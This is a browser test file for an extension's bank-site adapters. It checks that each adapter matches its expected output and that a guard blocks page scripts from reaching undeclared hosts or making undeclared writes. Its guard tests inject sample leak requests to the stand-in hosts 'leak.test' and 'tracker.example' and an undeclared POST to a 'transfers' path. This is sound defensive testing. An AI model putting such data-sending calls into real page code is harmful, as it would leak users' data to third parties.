// SPDX-License-Identifier: AGPL-3.0-or-later
// X-3a's bundled adapters (adapters/<name>/, ADR-1003, tests/helpers/bundled.mjs) in both browsers, as the
// release build bundles them: each gives on its synthetic pages exactly
// what its harness run in Node gives (its expected.json), and the guard
// holds its run to its manifest. Page code sending to a host the adapter
// doesn't declare reaches nothing and is named in the run's notice (the run
// goes on); page code sending a write the adapter doesn't declare reaches
// nothing and is named with its path, the run going on too (ADR-1002
// decision 26). The synthetic sites answer at the
// institutions' own hosts, through the test proxy only (sites.mjs): no
// request leaves the machine.

import assert from 'node:assert/strict';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';

import { BROWSERS, expectedOf, readJson, runOn, Site, suite } from './harness.mjs';
import { ROOT } from './extension.mjs';
import { STREAMS } from '../helpers/bundled.mjs';

const ADAPTERS = path.join(ROOT, 'adapters');
/** Hosts the page's code sends to that no adapter declares: one the test build may reach, one it may not. */
const TRACKERS = 'https://tracker.example https://leak.test';
const names = STREAMS.x3a;

/** A manifest's host patterns, without their purposes (a host may be `{host, purpose}`, ADR-1009). */
const hostNames = (manifest) => manifest.hosts.map((h) => (typeof h === 'string' ? h : h.host));

function adapterPackage(name) {
  const dir = path.join(ADAPTERS, name);
  const setup = readJson(path.join(dir, 'harness.json'));
  return { manifest: readJson(path.join(dir, 'adapter.json')), setup, pages: path.resolve(dir, setup.pages), expected: readJson(path.join(dir, 'expected.json')) };
}

/**
 * What the page's own scripts do as it loads: send the headers the harness
 * says the page sends (to the adapter's first write on that host, else its
 * page), and set up what an adapter's page functions read (BMO: its key in
 * IndexedDB and its XSRF cookie, as tests/helpers/pages.mjs gives them in Node).
 */
function appScript(pkg, extra = '') {
  const { manifest, setup } = pkg;
  const sends = (setup.page.sent_headers || []).reduce((by, h) => ({ ...by, [h.host]: { ...by[h.host], [h.name]: h.value } }), {});
  const calls = Object.entries(sends).map(([host, headers]) => {
    const write = (manifest.writes || []).find((w) => new URL(w.url).hostname === host);
    const init = write ? { method: 'POST', headers: { ...headers, 'content-type': 'application/json' }, body: '{}' } : { headers };
    return `fetch(${JSON.stringify(write ? write.url : setup.page.url)}, ${JSON.stringify(init)}).catch(() => {});`;
  });
  const bmo = manifest.id !== 'ilconto.bmo' ? '' : `
    document.cookie = 'XSRF-TOKEN=xsrf%2Dsynthetic%2D4Lp; path=/; secure';
    const pair = await crypto.subtle.generateKey({ name: 'RSA-PSS', modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: 'SHA-256' }, false, ['sign', 'verify']);
    const { kty, n, e } = await crypto.subtle.exportKey('jwk', pair.publicKey);
    await new Promise((resolve, reject) => {
      const open = indexedDB.open('biometric-plugin', 1);
      open.onupgradeneeded = () => open.result.createObjectStore('dpop-keys', { keyPath: 'userId' });
      open.onerror = () => reject(open.error);
      open.onsuccess = () => {
        const tx = open.result.transaction('dpop-keys', 'readwrite');
        tx.objectStore('dpop-keys').put({ userId: 'user-synthetic-1', privateKey: pair.privateKey, jwk: { kty, n, e, alg: 'PS256' } });
        tx.oncomplete = () => { open.result.close(); resolve(); };
      };
    });`;
  // `extra` runs in the run's tab only: the person's tab is opened first, and
  // its session storage (copied into the run's tab) is marked after it loaded.
  // Read as the script starts, before anything it waits for.
  const guarded = extra ? `if (runTab) {${extra}\n    }` : '';
  return `(async () => {
    const runTab = sessionStorage.getItem('__ilcontoTestRun') === '1';${bmo}
    ${calls.join('\n    ')}
    ${guarded}
  })();`;
}

for (const name of BROWSERS) {
  describe(`X-3a's bundled adapters in ${name}`, { concurrency: false }, () => {
    let world;
    before(async () => {
      world = await suite(name);
    });
    after(() => world.close());

    const reachedSince = (from, check) => world.sites.log.slice(from).filter((e) => e.url && !e.proxied && check(new URL(e.url), e));

    /** A run of `name`'s adapter on its pages, its page's scripts doing `extra` too. */
    async function run(pkg, extra) {
      const { manifest, setup } = pkg;
      const origin = new URL(setup.page.url).origin;
      const sources = hostNames(manifest).map((h) => `https://${h}`).join(' ');
      // The page's own policy, as a bank's: scripts from itself only, its APIs
      // on its hosts, and the trackers it lets its code reach (which the guard blocks).
      world.sites.state.csp = `default-src 'self' ${sources} ${TRACKERS}; script-src 'self'; object-src 'none'`;
      world.sites.state.pages.set(`${origin}/__test/app.js`, { status: 200, type: 'text/javascript', body: Buffer.from(appScript(pkg, extra)) });
      world.sites.state.inject = (url) => (url.origin === origin ? '<script src="/__test/app.js"></script>' : '');
      try {
        return await runOn(world, {
          site: new Site(pkg.pages),
          url: setup.page.url,
          setup: { ...setup.page, session_storage: { ...setup.page.session_storage, __ilcontoTestRun: '1' } },
          adapter: { kind: 'bundled', id: manifest.id },
          since: setup.since,
          clock: setup.now === undefined ? undefined : { now: Date.parse(setup.now) },
        });
      } finally {
        world.sites.state.inject = null;
        world.sites.state.csp = null;
      }
    }

    for (const adapter of names) {
      const pkg = adapterPackage(adapter);

      test(`${adapter} gives what its harness run gives`, async () => {
        const report = await run(pkg);
        assert.deepEqual(expectedOf(report), pkg.expected);
        assert.deepEqual(report.adapter, { kind: 'bundled', id: pkg.manifest.id, version: pkg.manifest.version });
        assert.equal(report.notice, null, 'nothing was blocked');
      });

      test(`${adapter}: the page's requests to hosts it doesn't declare reach nothing, and are named`, async () => {
        const from = world.sites.log.length;
        const report = await run(pkg, `
          fetch('https://leak.test/collect?data=1', { mode: 'no-cors' }).catch(() => {});
          fetch('https://tracker.example/pixel?data=2', { mode: 'no-cors' }).catch(() => {});`);
        assert.deepEqual(expectedOf(report), pkg.expected, 'the run goes on');
        assert.deepEqual(reachedSince(from, (u) => u.hostname === 'tracker.example' || u.hostname.endsWith('.test')), []);
        assert.deepEqual(world.sites.log.slice(from).filter((e) => e.connect && e.connect.endsWith('.test')), []);
        const hosts = report.notice.blocked.map((b) => b.host);
        for (const host of ['leak.test', 'tracker.example']) assert.ok(hosts.includes(host), `${host} in ${hosts.join()}`);
        assert.equal(report.notice.write, false);
      });

      test(`${adapter}: the page's own write it doesn't declare reaches nothing, is listed with its path, and the run goes on`, async () => {
        const host = hostNames(pkg.manifest)[0];
        const from = world.sites.log.length;
        const report = await run(pkg, `fetch('https://${host}/__test/undeclared/transfers?amount=1', { method: 'POST', body: 'amount=1' }).catch(() => {});`);
        assert.deepEqual(expectedOf(report), pkg.expected, 'the run goes on (the user\'s decision of 2026-11-29)');
        assert.deepEqual(reachedSince(from, (u) => u.pathname.startsWith('/__test/undeclared')), []);
        assert.equal(report.notice.write, false);
        assert.deepEqual(report.notice.page_writes, [`POST ${host}/__test/undeclared/transfers with a query`]);
        assert.doesNotMatch(JSON.stringify(report.notice), /amount=/);
      });
    }

    test('no rule of the guard is left once the runs end', async () => {
      const rules = await world.browser.send({ ilcontoTest: 'rules' });
      assert.deepEqual(rules.value, []);
    });
  });
}
